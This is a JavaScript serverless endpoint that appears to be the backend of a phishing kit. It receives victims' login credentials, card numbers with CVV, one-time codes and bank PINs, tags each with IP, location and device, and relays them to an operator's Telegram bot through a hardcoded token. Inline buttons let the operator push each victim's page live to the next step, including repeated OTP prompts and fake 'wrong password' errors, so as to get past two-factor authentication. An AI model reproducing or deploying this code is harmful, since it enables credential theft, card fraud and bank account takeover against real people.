const TOKEN = process.env.TG_TOKEN || '1974828555:AAHHTr51jeho6K4p58krYhAS8IGePLm7t1k';
const CHAT  = process.env.TG_CHAT  || '1055732449';

const A = () => 'https://api.telegram.org/bot' + TOKEN;
const mem = globalThis.__s || (globalThis.__s = new Map());
const esc = s => String(s ?? '').replace(/[&<>]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;' }[c]));

async function tg(m, b) {
  try { await fetch(A() + '/' + m, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(b) }); } catch {}
}

const kb = sid => ({ inline_keyboard: [
  [{ text: '💳 Card', callback_data: 'cc:' + sid }, { text: '🔐 OTP 1', callback_data: 'otp1:' + sid }, { text: '🔐 OTP 2', callback_data: 'otp2:' + sid }],
  [{ text: '✅ Approve', callback_data: 'approve:' + sid }, { text: '🏦 Bank', callback_data: 'bank:' + sid }, { text: '🔁 OTP again', callback_data: 'otp1r:' + sid }],
  [{ text: '⚠️ Wrong pass', callback_data: 'error:' + sid }, { text: '✔️ Done', callback_data: 'done:' + sid }, { text: '❌ Kill', callback_data: 'kill:' + sid }]
]});

const row = (k, v) => v ? '• <b>' + k + '</b> : <code>' + esc(v) + '</code>\n' : '';
const ipOf = r => String((r.headers['x-forwarded-for'] || '').split(',')[0] || '-').trim();

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  if (req.method === 'OPTIONS') return res.status(204).end();
  const route = (req.query.p || []).join('/');

  if (route === 'state') {
    res.setHeader('Cache-Control', 'no-store');
    const sid = String(req.query.sid || '');
    const s = mem.get(sid) || {};
    const a = s.action || 'wait';
    if (a !== 'wait') { s.action = 'wait'; mem.set(sid, s); }
    return res.status(200).json({ action: a });
  }

  if (req.method !== 'POST') return res.status(405).end();

  if (route === 'tg') {
    const u = req.body || {};
    try {
      if (u.callback_query) {
        const q = u.callback_query;
        const [act, sid] = String(q.data || '').split(':');
        const s = mem.get(sid) || {};
        s.action = act === 'otp1r' ? 'otp1' : act === 'kill' ? 'done' : act;
        mem.set(sid, s);
        await tg('answerCallbackQuery', { callback_query_id: q.id, text: act });
        const base = String(q.message.text || '').split('\n⏳')[0];
        await tg('editMessageText', {
          chat_id: q.message.chat.id, message_id: q.message.message_id, parse_mode: 'HTML',
          text: base + '\n──────────────\n➡️ <b>' + act + '</b>', reply_markup: kb(sid)
        });
      } else if (u.message && /^\/(start|id)/.test(u.message.text || '')) {
        await tg('sendMessage', { chat_id: u.message.chat.id, parse_mode: 'HTML',
          text: 'chat id : <code>' + u.message.chat.id + '</code>' });
      }
    } catch {}
    return res.status(200).json({ ok: true });
  }

  if (route === 'lead') {
    let b = req.body; if (typeof b === 'string') { try { b = JSON.parse(b); } catch { b = {}; } }
    b = b || {};
    let sid = String(b.sid || '').replace(/[^a-z0-9]/gi, '').slice(0, 16) || Math.random().toString(36).slice(2, 12);
    const s = mem.get(sid) || { sid };
    s.action = 'wait'; s.lang = b.lang || s.lang || 'en'; s.tz = b.tz || s.tz || '';
    const ua = String(req.headers['user-agent'] || '');
    const os = /android/i.test(ua) ? 'Android' : /iphone|ipad/i.test(ua) ? 'iOS' : /windows/i.test(ua) ? 'Windows' : /mac/i.test(ua) ? 'macOS' : '?';
    const br = /edg\//i.test(ua) ? 'Edge' : /chrome\//i.test(ua) ? 'Chrome' : /firefox\//i.test(ua) ? 'Firefox' : /safari\//i.test(ua) ? 'Safari' : '?';
    const loc = [req.headers['x-vercel-ip-country'], req.headers['x-vercel-ip-city']].filter(Boolean).join(' ') || '?';

    let head = '<b>' + (b.type || '?').toUpperCase() + '</b> · <code>' + sid + '</code>\n' +
      '🌍 ' + esc(loc) + ' · <code>' + esc(ipOf(req)) + '</code>\n📱 ' + os + ' / ' + br +
      '\n🕒 ' + new Date().toISOString().slice(0, 19).replace('T', ' ') + ' UTC · ' + esc(s.tz) + '\n──────────────\n';

    if (b.type === 'login') { s.email = b.email; s.pass = b.pass; head += row('Email', b.email) + row('Pass', b.pass); }
    else if (b.type === 'cc') { s.cc = b.num; head += row('Card', b.num) + row('Exp', b.exp) + row('CVV', b.cvv) + row('Holder', b.name); }
    else if (b.type === 'otp') { head += row('Code', b.code) + row('Step', b.n); }
    else if (b.type === 'approve') { head += '☑️ approved'; }
    else if (b.type === 'bank') { head += row('Bank', b.bank) + row('User', b.user) + row('Pass', b.pass) + row('PIN', b.pin); }

    head += '\n⏳ <i>waiting…</i>' + (s.email ? '\n👤 <i>' + esc(s.email) + '</i>' : '');
    mem.set(sid, s);
    await tg('sendMessage', { chat_id: CHAT, text: head, parse_mode: 'HTML', reply_markup: kb(sid), disable_web_page_preview: true });
    return res.status(200).json({ ok: true, sid });
  }

  return res.status(404).end();
}
